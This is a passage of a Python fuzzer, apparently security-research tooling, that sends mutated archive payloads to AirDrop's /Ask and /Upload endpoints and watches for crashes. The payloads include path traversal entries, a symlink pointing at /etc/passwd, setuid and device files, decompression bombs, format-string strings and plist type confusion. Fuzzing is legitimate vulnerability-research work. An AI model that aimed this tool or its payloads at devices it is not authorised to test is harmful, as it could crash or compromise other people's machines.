    """Unicode filenames — NFC/NFD normalization confusion on APFS/HFS+."""
    import unicodedata
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    names = [
        unicodedata.normalize("NFD", "./café.txt"),      # decomposed é
        unicodedata.normalize("NFC", "./café.txt"),      # composed é
        "./\u202Efdp.txt",                                # RTL override
        "./test\uFEFF.txt",                               # BOM char in name
        "./\u0000\u0001\u0002.txt",                       # control chars
        "./" + "가" * 200 + ".txt",                       # Korean (multibyte)
        "./" + "\U0001F4A9" * 50,                         # emoji (4-byte UTF-8)
    ]
    fn = random.choice(names).encode("utf-8") + b"\x00"
    ar += odc_entry(fn, b"unicode test\n", mode=M_FILE, ino=2, mtime=now)
    ar += odc_trailer()
    return "cpio_unicode_filename", dvzip_compress(bytes(ar))


def mut_cpio_duplicate_filenames() -> Tuple[str, bytes]:
    """Multiple entries with identical names — double extraction / overwrite."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./test.txt\x00", b"FIRST_VERSION\n",
                    mode=M_FILE, ino=2, mtime=now)
    ar += odc_entry(b"./test.txt\x00", b"SECOND_VERSION_OVERWRITE\n",
                    mode=M_FILE, ino=3, mtime=now)
    ar += odc_entry(b"./test.txt\x00", b"THIRD_VERSION\n",
                    mode=M_FILE, ino=4, mtime=now)
    ar += odc_trailer()
    return "cpio_duplicate_names", dvzip_compress(bytes(ar))


# ─── Group 2: DVZip Decompression Attacks ─────────────────────────────────

def mut_dvzip_chunk_length_mismatch() -> Tuple[str, bytes]:
    """DVZip chunk declares wrong length — read past buffer."""
    cpio = build_simple_cpio("test.txt", b"test\n")
    compressed = zlib.compress(cpio, 6)
    wrong_len = random.choice([
        len(compressed) + random.randint(100, 10000),
        len(compressed) * 2,
        len(compressed) - max(1, len(compressed) // 2),
        1,
        0,
    ])
    return "dvzip_length_mismatch", struct.pack(">I", wrong_len) + compressed


def mut_dvzip_chunk_overflow() -> Tuple[str, bytes]:
    """DVZip chunk length = INT_MAX/UINT_MAX — integer overflow."""
    cpio = build_simple_cpio("test.txt", b"test\n")
    compressed = zlib.compress(cpio, 6)
    length = random.choice([
        0x7FFFFFFF, 0x80000000, 0xFFFFFFFF, 0xFFFFFFFE,
        0x7FFFFFFE, 0x10000001, 0x40000000,
    ])
    return "dvzip_int_overflow", struct.pack(">I", length) + compressed


def mut_dvzip_bomb_100mb() -> Tuple[str, bytes]:
    """Decompression bomb: tiny compressed → 100MB decompressed."""
    bomb_data = b"\x00" * (100 * 1024 * 1024)
    compressed = zlib.compress(bomb_data, 9)
    return "dvzip_bomb_100mb", struct.pack(">I", len(compressed)) + compressed


def mut_dvzip_bomb_nested() -> Tuple[str, bytes]:
    """Nested compression: compress(compress(compress(...)))."""
    data = build_simple_cpio("test.txt", b"A" * 1024)
    for _ in range(random.randint(3, 8)):
        data = zlib.compress(data, 9)
    return "dvzip_nested_compress", struct.pack(">I", len(data)) + data


def mut_dvzip_corrupt_zlib() -> Tuple[str, bytes]:
    """Valid chunk length, corrupted zlib data — error recovery."""
    cpio = build_simple_cpio("test.txt", b"test\n")
    compressed = bytearray(zlib.compress(cpio, 6))
    # Corrupt random bytes
    for _ in range(random.randint(1, 20)):
        if compressed:
            pos = random.randint(0, len(compressed) - 1)
            compressed[pos] ^= random.randint(1, 255)
    return "dvzip_corrupt_zlib", struct.pack(">I", len(compressed)) + bytes(compressed)


def mut_dvzip_truncated_chunk() -> Tuple[str, bytes]:
    """Declare full length but truncate data mid-stream."""
    cpio = build_simple_cpio("test.txt", b"test data\n")
    compressed = zlib.compress(cpio, 6)
    cut = random.randint(1, max(1, len(compressed) - 1))
    return "dvzip_truncated", struct.pack(">I", len(compressed)) + compressed[:cut]


def mut_dvzip_zero_chunks() -> Tuple[str, bytes]:
    """Zero-length chunk(s) — test empty chunk handling."""
    normal = dvzip_compress(build_simple_cpio("test.txt", b"test\n"))
    # Prepend zero-length chunks
    prefix = b""
    for _ in range(random.randint(1, 10)):
        prefix += struct.pack(">I", 0)
    return "dvzip_zero_chunks", prefix + normal


def mut_dvzip_wrong_compression() -> Tuple[str, bytes]:
    """Use gzip instead of raw zlib — format confusion."""
    cpio = build_simple_cpio("test.txt", b"test\n")
    method = random.choice(["gzip", "raw", "double_zlib", "lzma"])
    if method == "gzip":
        data = gzip_compress(cpio)
    elif method == "raw":
        data = cpio  # No compression
    elif method == "double_zlib":
        data = zlib.compress(zlib.compress(cpio, 6), 6)
    elif method == "lzma":
        import lzma
        data = lzma.compress(cpio)
    return f"dvzip_wrong_{method}", struct.pack(">I", len(data)) + data


def mut_dvzip_many_tiny_chunks() -> Tuple[str, bytes]:
    """Split into 1-byte source chunks — many alloc/dealloc cycles."""
    cpio = build_simple_cpio("test.txt", b"test\n")
    return "dvzip_1byte_chunks", dvzip_compress(cpio, chunk_size=1)


def mut_dvzip_interleaved_garbage() -> Tuple[str, bytes]:
    """Valid chunks with garbage between — test parser state machine."""
    cpio = build_simple_cpio("test.txt", b"test\n")
    out = bytearray()
    off = 0
    while off < len(cpio):
        chunk_size = 0x1000
        c = zlib.compress(cpio[off:off + chunk_size], 6)
        out += struct.pack(">I", len(c)) + c
        # Insert garbage
        garbage_len = random.randint(1, 100)
        out += bytes(random.randint(0, 255) for _ in range(garbage_len))
        off += chunk_size
    return "dvzip_interleaved_garbage", bytes(out)


def mut_dvzip_empty() -> Tuple[str, bytes]:
    """Completely empty DVZip body."""
    return "dvzip_empty", b""


# ─── Group 3: Gzip Wrapper Attacks ──────────────────────────────────────────

def mut_gzip_wrapped_cpio() -> Tuple[str, bytes]:
    """Send gzip-wrapped CPIO instead of DVZip — test format detection."""
    cpio = build_simple_cpio("test.txt", b"hello gzip\n")
    return "gzip_wrapped_cpio", gzip_compress(cpio)


def mut_gzip_bomb() -> Tuple[str, bytes]:
    """Gzip decompression bomb."""
    data = b"\x00" * (50 * 1024 * 1024)
    return "gzip_bomb_50mb", gzip_compress(data)


def mut_gzip_corrupt() -> Tuple[str, bytes]:
    """Corrupted gzip data."""
    cpio = build_simple_cpio("test.txt", b"test\n")
    gz = bytearray(gzip_compress(cpio))
    for _ in range(random.randint(1, 10)):
        if gz:
            pos = random.randint(0, len(gz) - 1)
            gz[pos] ^= random.randint(1, 255)
    return "gzip_corrupt", bytes(gz)


def mut_gzip_truncated() -> Tuple[str, bytes]:
    """Truncated gzip stream."""
    cpio = build_simple_cpio("test.txt", b"test\n")
    gz = gzip_compress(cpio)
    cut = random.randint(10, len(gz) - 1)
    return "gzip_truncated", gz[:cut]


# ─── Group 4: ZIP/PKZip Attacks ─────────────────────────────────────────────

def mut_pkzip_normal() -> Tuple[str, bytes]:
    """Standard ZIP file — exercises extractPKZip code path."""
    return "pkzip_normal", build_pkzip("test.txt", b"hello zip\n")


def mut_pkzip_path_traversal() -> Tuple[str, bytes]:
    """ZIP with path traversal in entry name."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("../../../tmp/zip_escape", "ZIP_TRAVERSAL_PROOF\n")
    return "pkzip_path_traversal", buf.getvalue()


def mut_pkzip_symlink() -> Tuple[str, bytes]:
    """ZIP with symlink entry (Unix extension)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        info = zipfile.ZipInfo("symlink_test")
        info.create_system = 3  # Unix
        info.external_attr = (M_SLINK << 16) | 0o777
        zf.writestr(info, "/etc/passwd")
    return "pkzip_symlink", buf.getvalue()


def mut_pkzip_bomb() -> Tuple[str, bytes]:
    """ZIP bomb — highly compressed zeros."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("bomb.bin", b"\x00" * (10 * 1024 * 1024))
    return "pkzip_bomb_10mb", buf.getvalue()


def mut_pkzip_many_files() -> Tuple[str, bytes]:
    """ZIP with 500 files — resource exhaustion."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for i in range(500):
            zf.writestr(f"file_{i:04d}.txt", f"data_{i}\n")
    return "pkzip_500_files", buf.getvalue()


def mut_pkzip_long_filename() -> Tuple[str, bytes]:
    """ZIP entry with very long filename."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        name = "A" * random.choice([256, 1024, 4096, 65535])
        zf.writestr(name, "long name test\n")
    return "pkzip_long_filename", buf.getvalue()


def mut_pkzip_corrupt() -> Tuple[str, bytes]:
    """Corrupted ZIP file — magic & structure."""
    z = bytearray(build_pkzip("test.txt", b"test\n"))
    for _ in range(random.randint(1, 15)):
        if z:
            pos = random.randint(0, len(z) - 1)
            z[pos] ^= random.randint(1, 255)
    return "pkzip_corrupt", bytes(z)


def mut_pkzip_nested() -> Tuple[str, bytes]:
    """ZIP inside a ZIP — recursive extraction test."""
    inner = build_pkzip("inner.txt", b"inner content\n")
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("inner.zip", inner)
    return "pkzip_nested", buf.getvalue()


# ─── Group 5: /Ask Plist Mutations ──────────────────────────────────────────

def mut_ask_filesize_mismatch(filename: str, actual_size: int) -> dict:
    """/Ask declares FileSize that doesn't match Upload data."""
    plist, tid = make_ask_plist(filename=filename, filesize=actual_size)
    plist["Files"][0]["FileSize"] = random.choice([
        0, -1, actual_size + 0x7FFFFFFF, 0xFFFFFFFF,
        actual_size * 1000, 1,
    ])
    return plist


def mut_ask_bompath_traversal(filename: str) -> dict:
    """FileBomPath with path traversal — affects where BOM extracts."""
    plist, tid = make_ask_plist(filename=filename)
    plist["Files"][0]["FileBomPath"] = random.choice([
        "../../../tmp/bom_escape",
        "./../../../Library/bom_escape",
        "./\x00/../../../tmp/escape",
        "/" + "A" * 4096,
        "." * 1000,
        "",
    ])
    return plist


def mut_ask_many_files() -> dict:
    """/Ask with 1000 file entries — allocation exhaustion."""
    plist, tid = make_ask_plist()
    plist["Files"] = []
    for i in range(1000):
        plist["Files"].append({
            "FileName": f"file_{i:04d}.txt",
            "FileType": "public.data",
            "FileSize": random.randint(1, 1000000),
            "FileBomPath": f"./file_{i:04d}.txt",
            "FileIsDirectory": False,
            "ShouldConvertMediaFormats": False,
        })
    return plist


def mut_ask_type_confusion() -> dict:
    """Type confusion in /Ask plist fields."""
    plist, tid = make_ask_plist()
    field = random.choice(["TransferID", "Files", "SenderComputerName",
                           "BundleID", "ConvertMediaFormats", "Items"])
    confuse_values = [
        42, -1, True, False, b"\xff" * 100, [], {}, "",
        "A" * 65536, None, [[[[[]]]]],
        {"nested": {"deep": {"very": "deep"}}},
    ]
    plist[field] = random.choice(confuse_values)
    return plist


def mut_ask_directory_entry() -> dict:
    """Declare file as directory — type confusion during extraction."""
    plist, tid = make_ask_plist()
    plist["Files"][0]["FileIsDirectory"] = True
    plist["Files"][0]["FileType"] = "public.folder"
    return plist


def mut_ask_huge_filesize() -> dict:
    """Declare absurdly large FileSize — allocation bomb."""
    plist, tid = make_ask_plist()
    plist["Files"][0]["FileSize"] = random.choice([
        0x7FFFFFFF, 0xFFFFFFFF, 0x7FFFFFFFFFFFFFFF,
        10 * 1024 * 1024 * 1024,  # 10GB
    ])
    return plist


def mut_ask_format_string() -> dict:
    """Format string payloads in string fields."""
    plist, tid = make_ask_plist()
    fmtstr = random.choice([
        "%n%n%n%n%n%n", "%s%s%s%s%s%s", "%x" * 100, "%p" * 100,
        "%d" * 200, "AAAA%08x.%08x.%08x.%08x.%08x.%n",
    ])
    target = random.choice(["SenderComputerName", "BundleID",
                            "SenderModelName", "SenderID"])
    plist[target] = fmtstr
    plist["Files"][0]["FileName"] = fmtstr
    return plist


def mut_ask_special_uti() -> dict:
    """Interesting UTI types — may trigger special handling code."""
    plist, tid = make_ask_plist()
    utis = [
        "com.apple.property-list",
        "com.apple.mobileconfig",
        "com.apple.application-bundle",
        "com.apple.installer-package-archive",
        "public.executable",
        "public.shell-script",
        "com.apple.applescript.script",
        "com.apple.disk-image",
        "public.x509-certificate",
        "com.apple.pkcs12",
        "dyn.age80",  # dynamic UTI
        "",
        "A" * 1000,
    ]
    plist["Files"][0]["FileType"] = random.choice(utis)
    return plist


# ─── Group 6: Metadata Consistency Attacks ──────────────────────────────────

def mut_ask_upload_mismatch_filename() -> Tuple[dict, bytes]:
    """Ask says filename=X, Upload CPIO has filename=Y — mismatch."""
    ask_plist, tid = make_ask_plist(filename="claimed.txt")
    cpio = build_simple_cpio("actual_different.txt", b"mismatch test\n")
    upload = dvzip_compress(cpio)
    return ask_plist, upload


def mut_ask_upload_mismatch_size() -> Tuple[dict, bytes]:
    """Ask says FileSize=X, actual data is much larger."""
    content = b"A" * random.choice([10000, 100000, 1000000])
    ask_plist, tid = make_ask_plist(filename="test.txt", filesize=1)  # Claims 1 byte
    cpio = build_simple_cpio("test.txt", content)
    upload = dvzip_compress(cpio)
    return ask_plist, upload


def mut_ask_upload_extra_files() -> Tuple[dict, bytes]:
    """Ask declares 1 file, Upload has 10 — extra file injection."""
    ask_plist, tid = make_ask_plist(filename="test.txt", filesize=5)
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./test.txt\x00", b"hello", mode=M_FILE, ino=2, mtime=now)
    for i in range(9):
        fn = f"./extra_{i}.txt".encode() + b"\x00"
        ar += odc_entry(fn, f"injected_{i}\n".encode(), mode=M_FILE,
                        ino=i + 3, mtime=now)
    ar += odc_trailer()
    upload = dvzip_compress(bytes(ar))
    return ask_plist, upload


# ─────────────────────────────────────────────────────────────────────────────
#  STRATEGY REGISTRY
# ─────────────────────────────────────────────────────────────────────────────

# Strategies that produce (name, upload_bytes)
ARCHIVE_STRATEGIES = [
    # CPIO structure
    mut_cpio_newc_format,
    mut_cpio_crc_format,
    mut_cpio_binary_le,
    mut_cpio_mixed_formats,
    mut_cpio_namesize_overflow,
    mut_cpio_namesize_zero,
    mut_cpio_namesize_one,
    mut_cpio_filesize_huge,
    mut_cpio_filesize_negative,
    mut_cpio_filesize_zero_with_data,
    mut_cpio_path_traversal_variants,
    mut_cpio_symlink_chain,
    mut_cpio_symlink_circular,
    mut_cpio_symlink_follow_write,
    mut_cpio_hardlink_same_ino,
    mut_cpio_device_files,
    mut_cpio_setuid_files,
    mut_cpio_1000_files,
    mut_cpio_deep_dirs,
    mut_cpio_long_filename,
    mut_cpio_null_in_filename,
    mut_cpio_no_trailer,
    mut_cpio_double_trailer,
    mut_cpio_corrupt_header_fields,
    mut_cpio_non_octal_digits,
    mut_cpio_truncated,
    mut_cpio_unicode_filename,
    mut_cpio_duplicate_filenames,
    # DVZip decompression
    mut_dvzip_chunk_length_mismatch,
    mut_dvzip_chunk_overflow,
    mut_dvzip_bomb_100mb,
    mut_dvzip_bomb_nested,
    mut_dvzip_corrupt_zlib,
    mut_dvzip_truncated_chunk,
    mut_dvzip_zero_chunks,
    mut_dvzip_wrong_compression,
    mut_dvzip_many_tiny_chunks,
    mut_dvzip_interleaved_garbage,
    mut_dvzip_empty,
    # Gzip wrapper
    mut_gzip_wrapped_cpio,
    mut_gzip_bomb,
    mut_gzip_corrupt,
    mut_gzip_truncated,
    # ZIP/PKZip
    mut_pkzip_normal,
    mut_pkzip_path_traversal,
    mut_pkzip_symlink,
    mut_pkzip_bomb,
    mut_pkzip_many_files,
    mut_pkzip_long_filename,
    mut_pkzip_corrupt,
    mut_pkzip_nested,
]

# Additional byte-level havoc on any produced payload
def havoc_mutate(data: bytes, intensity: int = 3) -> bytes:
    """AFL-style havoc: bitflips, insertions, deletions, block ops."""
    buf = bytearray(data)
    if not buf:
        return bytes(buf)
    for _ in range(intensity):
        op = random.choice(["flip", "insert", "delete", "overwrite",
                            "dup_block", "zero_range", "arith", "swap"])
        pos = random.randint(0, max(len(buf) - 1, 0))
        if op == "flip":
            buf[pos] ^= (1 << random.randint(0, 7))
        elif op == "insert":
            ins = bytes(random.randint(0, 255) for _ in range(random.randint(1, 16)))
            buf[pos:pos] = ins
        elif op == "delete" and len(buf) > 1:
            dlen = random.randint(1, min(8, len(buf) - pos))
            del buf[pos:pos + dlen]
        elif op == "overwrite":
            length = random.randint(1, min(16, len(buf) - pos))
            for i in range(length):
                buf[pos + i] = random.randint(0, 255)
        elif op == "dup_block":
            blen = random.randint(1, min(64, len(buf) - pos))
            chunk = bytes(buf[pos:pos + blen])
            buf[pos:pos] = chunk * random.randint(1, 4)
        elif op == "zero_range":
            zlen = random.randint(1, min(32, len(buf) - pos))
            buf[pos:pos + zlen] = b"\x00" * zlen
        elif op == "arith":
            buf[pos] = (buf[pos] + random.choice([-128, -1, 1, 127])) & 0xFF
        elif op == "swap" and len(buf) > 2:
            p2 = random.randint(0, len(buf) - 1)
            buf[pos], buf[p2] = buf[p2], buf[pos]
    return bytes(buf[:MAX_PAYLOAD_SIZE])


# ─────────────────────────────────────────────────────────────────────────────
#  FUZZER ENGINE
# ─────────────────────────────────────────────────────────────────────────────

class ArchiveFuzzer:
    """Main fuzzer: /Ask → /Upload with mutated archive payloads."""

    def __init__(self, target: str, port: int = DEFAULT_PORT,
                 interface: str = DEFAULT_INTERFACE,
                 ssh_host: str = None, output_dir: str = None,
                 timeout: float = 15, threads: int = 1):
        self.target = target
        self.port = port
        self.interface = interface
        self.timeout = timeout
        self.threads = threads
        self.output_dir = output_dir or os.path.join(
            os.path.dirname(os.path.abspath(__file__)),
            "fuzz_results",
            f"archive_{datetime.now().strftime('%Y%m%d_%H%M%S')}"
        )
        os.makedirs(self.output_dir, exist_ok=True)

        self.monitor = CrashMonitor(ssh_host) if ssh_host else None
        self.stats = {
            "total": 0, "success": 0, "ask_fail": 0, "upload_fail": 0,
            "crashes": 0, "errors": 0, "interesting": 0,
        }
        self.lock = threading.Lock()
        self.running = True
        self.start_time = time.time()
        self.consecutive_errors = 0
        self.max_consecutive_errors = 20  # back off after this many

    def _connect_with_retry(self, max_retries: int = 3) -> 'TLSConn':
        """Connect with exponential backoff retry."""
        for attempt in range(max_retries):
            try:
                return TLSConn(self.target, self.port, self.interface, self.timeout)
            except Exception as e:
                if attempt == max_retries - 1:
                    raise
                wait = 0.5 * (2 ** attempt)
                time.sleep(wait)
        raise OSError("Failed to connect after retries")

    def _send_fuzz_case(self, strategy_name: str, upload_data: bytes,
                        ask_plist: dict = None, content_type: str = "application/x-dvzip"):
        """Execute one fuzz case: /Ask → /Upload."""
        tid = str(uuid.uuid4()).upper()

        if ask_plist is None:
            ask_plist, tid = make_ask_plist(
                filename="test.txt",
                filesize=len(upload_data),
                transfer_id=tid,
            )
        else:
            if "TransferID" in ask_plist and isinstance(ask_plist["TransferID"], dict):
                tid = ask_plist["TransferID"].get("id", tid)
            else:
                ask_plist["TransferID"] = {"id": tid}

        ask_body = plist_encode(ask_plist)
        result = {
            "strategy": strategy_name,
            "tid": tid,
            "ask_status": None,
            "upload_status": None,
            "error": None,
            "elapsed": 0,
            "interesting": False,
        }
        t0 = time.time()

        # AirDrop protocol: /Ask and /Upload on the SAME TLS connection
        conn = None
        try:
            conn = self._connect_with_retry()
        except Exception as e:
            result["error"] = f"connect: {e}"
            with self.lock:
                self.stats["errors"] += 1
                self.stats["total"] += 1
            self._log_result(result, upload_data)
            return

        try:
            # Step 1: /Ask
            ask_status, _, ask_resp = conn.post(
                "/Ask", ask_body,
                content_type="application/octet-stream",
                timeout=self.timeout,
            )
            result["ask_status"] = ask_status

            if ask_status != 200:
                result["error"] = f"ask_rejected_{ask_status}"
                with self.lock:
                    self.stats["ask_fail"] += 1
                    self.stats["total"] += 1
                self._log_result(result, upload_data)
                return

            # Step 2: /Upload on the SAME connection
            upload_status, _, upload_resp = conn.post(
                "/Upload", upload_data,
                content_type=content_type,
                extra_headers={"TransferID": tid, "TotalBytes": "0"},
                chunked=False,
                timeout=self.timeout,
            )
            result["upload_status"] = upload_status
            result["elapsed"] = time.time() - t0

            # Check for interesting responses
            if upload_status >= 500:
                result["interesting"] = True
                result["error"] = f"server_error_{upload_status}"

            # Reset consecutive error counter on success
            with self.lock:
                self.consecutive_errors = 0

        except ConnectionResetError:
            result["error"] = "connection_reset"
            # Expected for malformed payloads — server cleanly rejects
        except ConnectionError as e:
            result["error"] = f"conn_error: {e}"
        except socket.timeout:
            result["error"] = "timeout"
            result["elapsed"] = time.time() - t0
            # Timeouts CAN be interesting (server stuck processing)
            if result["ask_status"] == 200:
                result["interesting"] = True
        except ssl.SSLError as e:
            result["error"] = f"ssl: {e}"
        except BrokenPipeError:
            result["error"] = "broken_pipe"
        except Exception as e:
            result["error"] = f"{type(e).__name__}: {e}"
            result["interesting"] = True
        finally:
            if conn:
                conn.close()
            result["elapsed"] = result.get("elapsed") or (time.time() - t0)

        # Check for crash
        if self.monitor:
            time.sleep(0.3)  # Wait for crash to manifest
            if self.monitor.check():
                result["interesting"] = True
                result["error"] = (result.get("error") or "") + " [CRASH_DETECTED]"
                with self.lock:
                    self.stats["crashes"] += 1
                # Wait for sharingd to restart
                time.sleep(2.0)

        # Track consecutive errors for backoff — only for connect/timeout errors
        if result.get("error") and result["error"] not in ("connection_reset", "broken_pipe"):
            with self.lock:
                self.consecutive_errors += 1
                if self.consecutive_errors >= self.max_consecutive_errors:
                    print(f"  [!] {self.consecutive_errors} consecutive connect errors, backing off 5s...",
                          flush=True)
                    self.consecutive_errors = 0
            if self.consecutive_errors == 0:
                time.sleep(5.0)  # backoff
        else:
            with self.lock:
                self.consecutive_errors = 0

        with self.lock:
            self.stats["total"] += 1
            if result["upload_status"] == 200:
                self.stats["success"] += 1
            if result["interesting"]:
                self.stats["interesting"] += 1

        self._log_result(result, upload_data)

    def _log_result(self, result: dict, payload: bytes):
        """Log and save interesting payloads."""
        strat = result["strategy"]
        ask = result["ask_status"]
        up = result["upload_status"]
        err = result.get("error", "")
        elapsed = result.get("elapsed", 0)

        with self.lock:
            total = self.stats["total"]

        tag = ""
        if result["interesting"]:
            tag = " *** INTERESTING ***"
            # Save payload
            safe_name = strat.replace("/", "_")[:80]
            path = os.path.join(
                self.output_dir,
                f"interesting_{total:06d}_{safe_name}.bin"
            )
            with open(path, "wb") as f:
                f.write(payload)
            # Save metadata
            with open(path + ".meta", "w") as f:
                f.write(f"strategy: {strat}\n")
                f.write(f"ask_status: {ask}\n")
                f.write(f"upload_status: {up}\n")
                f.write(f"error: {err}\n")
                f.write(f"elapsed: {elapsed:.2f}\n")
                f.write(f"payload_size: {len(payload)}\n")
                f.write(f"time: {datetime.now().isoformat()}\n")

        if result["interesting"] or total % 10 == 0 or result.get("upload_status") == 200:
            elapsed_total = time.time() - self.start_time
            rate = total / max(elapsed_total, 0.01)
            crashes = self.stats["crashes"]
            interesting = self.stats["interesting"]
            success = self.stats["success"]
            print(f"  [{total:>6}] {strat:<35} ask={ask} up={up} "
                  f"err={err!s:.<30} {elapsed:.1f}s  "
                  f"[{rate:.1f}/s  ok={success} {interesting}int  {crashes}crash]{tag}",
                  flush=True)

    def run_sequential(self, duration: float = 3600, rounds: int = None):
        """Run fuzz cases sequentially."""
        if self.monitor:
            self.monitor.get_pid()  # Initialize PID

        print(f"\n{'='*80}")
        print(f"  AirDrop Archive Parser Fuzzer")
        print(f"  Target: [{self.target}]:{self.port}")
        print(f"  Output: {self.output_dir}")
        print(f"  Strategies: {len(ARCHIVE_STRATEGIES)} deterministic + havoc")
        print(f"  Monitor: {'SSH → ' + self.monitor.ssh_host if self.monitor else 'none'}")
        print(f"  Duration: {duration}s")
        print(f"{'='*80}\n", flush=True)

        # Start heartbeat thread
        def heartbeat():
            while self.running:
                time.sleep(60)
                if not self.running:
                    break
                elapsed = time.time() - self.start_time
                s = self.stats
                rate = s['total'] / max(elapsed, 1)
                print(f"\n  ♥ HEARTBEAT {elapsed:.0f}s: total={s['total']} ok={s['success']} "
                      f"crashes={s['crashes']} interesting={s['interesting']} "
                      f"errors={s['errors']} rate={rate:.1f}/s\n", flush=True)
        hb = threading.Thread(target=heartbeat, daemon=True)
        hb.start()

        deadline = time.time() + duration if duration else float("inf")
        done = 0

        while self.running and time.time() < deadline:
            if rounds and done >= rounds:
                break

            # Phase 1: Run all deterministic strategies
            for strategy_fn in ARCHIVE_STRATEGIES:
                if not self.running or time.time() >= deadline:
                    break
                try:
                    name, upload_data = strategy_fn()
                    if len(upload_data) > MAX_PAYLOAD_SIZE:
                        upload_data = upload_data[:MAX_PAYLOAD_SIZE]
                    self._send_fuzz_case(name, upload_data)
                except Exception as e:
                    print(f"  [!] Strategy {strategy_fn.__name__} error: {e}")

            # Phase 2: Ask-level mutations with valid uploads
            ask_mutations = [
                ("ask_type_confusion", mut_ask_type_confusion, None),
                ("ask_many_files", mut_ask_many_files, None),
                ("ask_directory_entry", mut_ask_directory_entry, None),
                ("ask_huge_filesize", mut_ask_huge_filesize, None),
                ("ask_format_string", mut_ask_format_string, None),
                ("ask_special_uti", mut_ask_special_uti, None),
            ]
            for name, mut_fn, _ in ask_mutations:
                if not self.running or time.time() >= deadline:
                    break
                try:
                    ask = mut_fn()
                    upload = dvzip_compress(build_simple_cpio("test.txt", b"data\n"))
                    self._send_fuzz_case(name, upload, ask_plist=ask)
                except Exception as e:
                    print(f"  [!] Ask mutation {name} error: {e}")

            # Phase 3: Ask/Upload consistency mismatches
            mismatch_fns = [
                ("mismatch_filename", mut_ask_upload_mismatch_filename),
                ("mismatch_size", mut_ask_upload_mismatch_size),
                ("mismatch_extra_files", mut_ask_upload_extra_files),
            ]
            for name, mismatch_fn in mismatch_fns:
                if not self.running or time.time() >= deadline:
                    break
                try:
                    ask, upload = mismatch_fn()
                    self._send_fuzz_case(name, upload, ask_plist=ask)
                except Exception as e:
                    print(f"  [!] Mismatch {name} error: {e}")

            # Phase 4: FileBomPath mutations
            for _ in range(5):
                if not self.running or time.time() >= deadline:
                    break
                try:
                    ask = mut_ask_bompath_traversal("test.txt")
                    upload = dvzip_compress(build_simple_cpio("test.txt", b"bompath test\n"))
                    self._send_fuzz_case("ask_bompath_traversal", upload, ask_plist=ask)
                except Exception as e:
                    print(f"  [!] BomPath mutation error: {e}")

            # Phase 5: FileSize mismatch variants
            for _ in range(5):
                if not self.running or time.time() >= deadline:
                    break
                try:
                    content = b"X" * random.randint(10, 10000)
                    ask = mut_ask_filesize_mismatch("test.txt", len(content))
                    upload = dvzip_compress(build_simple_cpio("test.txt", content))
                    self._send_fuzz_case("ask_filesize_mismatch", upload, ask_plist=ask)
                except Exception as e:
                    pass

            # Phase 6: Smart havoc — ONLY on payload types that get up=200
            # These are the strategies that pass server validation
            ACCEPTED_STRATEGIES = [
                mut_cpio_corrupt_header_fields,  # corrupt uid/gid/dev/rdev/nlink
                mut_cpio_duplicate_filenames,
                mut_dvzip_chunk_length_mismatch,
                mut_dvzip_chunk_overflow,
                mut_dvzip_zero_chunks,
                mut_dvzip_many_tiny_chunks,
                mut_dvzip_interleaved_garbage,
            ]
            for _ in range(15):
                if not self.running or time.time() >= deadline:
                    break
                try:
                    strategy_fn = random.choice(ACCEPTED_STRATEGIES)
                    name, base_payload = strategy_fn()
                    mutated = havoc_mutate(base_payload, intensity=random.randint(1, 3))
                    self._send_fuzz_case(f"shavoc_{name}", mutated)
                except Exception:
                    pass

            # Phase 7: Corpus-guided single-byte mutation on valid payload
            # Build a known-good DVZip+odc CPIO, then flip one byte at a time
            for _ in range(20):
                if not self.running or time.time() >= deadline:
                    break
                try:
                    content = os.urandom(random.randint(1, 4096))
                    base_cpio = build_simple_cpio("test.txt", content)
                    base_dvzip = dvzip_compress(base_cpio)
                    buf = bytearray(base_dvzip)
                    # Pick 1-2 positions to mutate
                    for _ in range(random.randint(1, 2)):
                        pos = random.randint(0, len(buf) - 1)
                        op = random.choice(["flip", "zero", "ff", "arith", "boundary"])
                        if op == "flip":
                            buf[pos] ^= (1 << random.randint(0, 7))
                        elif op == "zero":
                            buf[pos] = 0
                        elif op == "ff":
                            buf[pos] = 0xFF
                        elif op == "arith":
                            buf[pos] = (buf[pos] + random.choice([-1, 1])) & 0xFF
                        elif op == "boundary":
                            buf[pos] = random.choice([0, 1, 0x7F, 0x80, 0xFE, 0xFF])
                    self._send_fuzz_case("corpus_1byte", bytes(buf))
                except Exception:
                    pass

            # Phase 8: CPIO field boundary values (systematic)
            boundary_values = [0, 1, 0o77, 0o77777, 0o777777, 0o100, 0o777]
            for bv in random.sample(boundary_values, min(4, len(boundary_values))):
                if not self.running or time.time() >= deadline:
                    break
                try:
                    now = int(time.time())
                    ar = bytearray()
                    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
                    ar += odc_entry(b"./test.txt\x00", b"boundary_test\n",
                                    mode=M_FILE, ino=bv, uid=bv, gid=bv,
                                    nlink=bv if bv > 0 else 1, mtime=bv,
                                    dev=bv, rdev=bv)
                    ar += odc_trailer()
                    upload = dvzip_compress(bytes(ar))
                    self._send_fuzz_case(f"boundary_{bv:06o}", upload)
                except Exception:
                    pass

            # Phase 9: Multiple files with interesting names
            name_payloads = [
                b"./\x00",                    # empty filename
                b"./.DS_Store\x00",           # macOS metadata
                b"./._test.txt\x00",          # Apple double
                b"./\xe2\x80\x8b\x00",        # zero-width space
                b"./..\x00",                  # parent dir name
                b"./test.txt/\x00",           # trailing slash on file
                b"./test.txt\x00\x00",        # double null
                b"./a" * 50 + b"\x00",        # very long ./a./a./a...
                b"./\x01\x02\x03\x04\x05\x00",  # control chars
                b"./test\ttab.txt\x00",       # tab in name
                b"./test\nnewline.txt\x00",   # newline in name
            ]
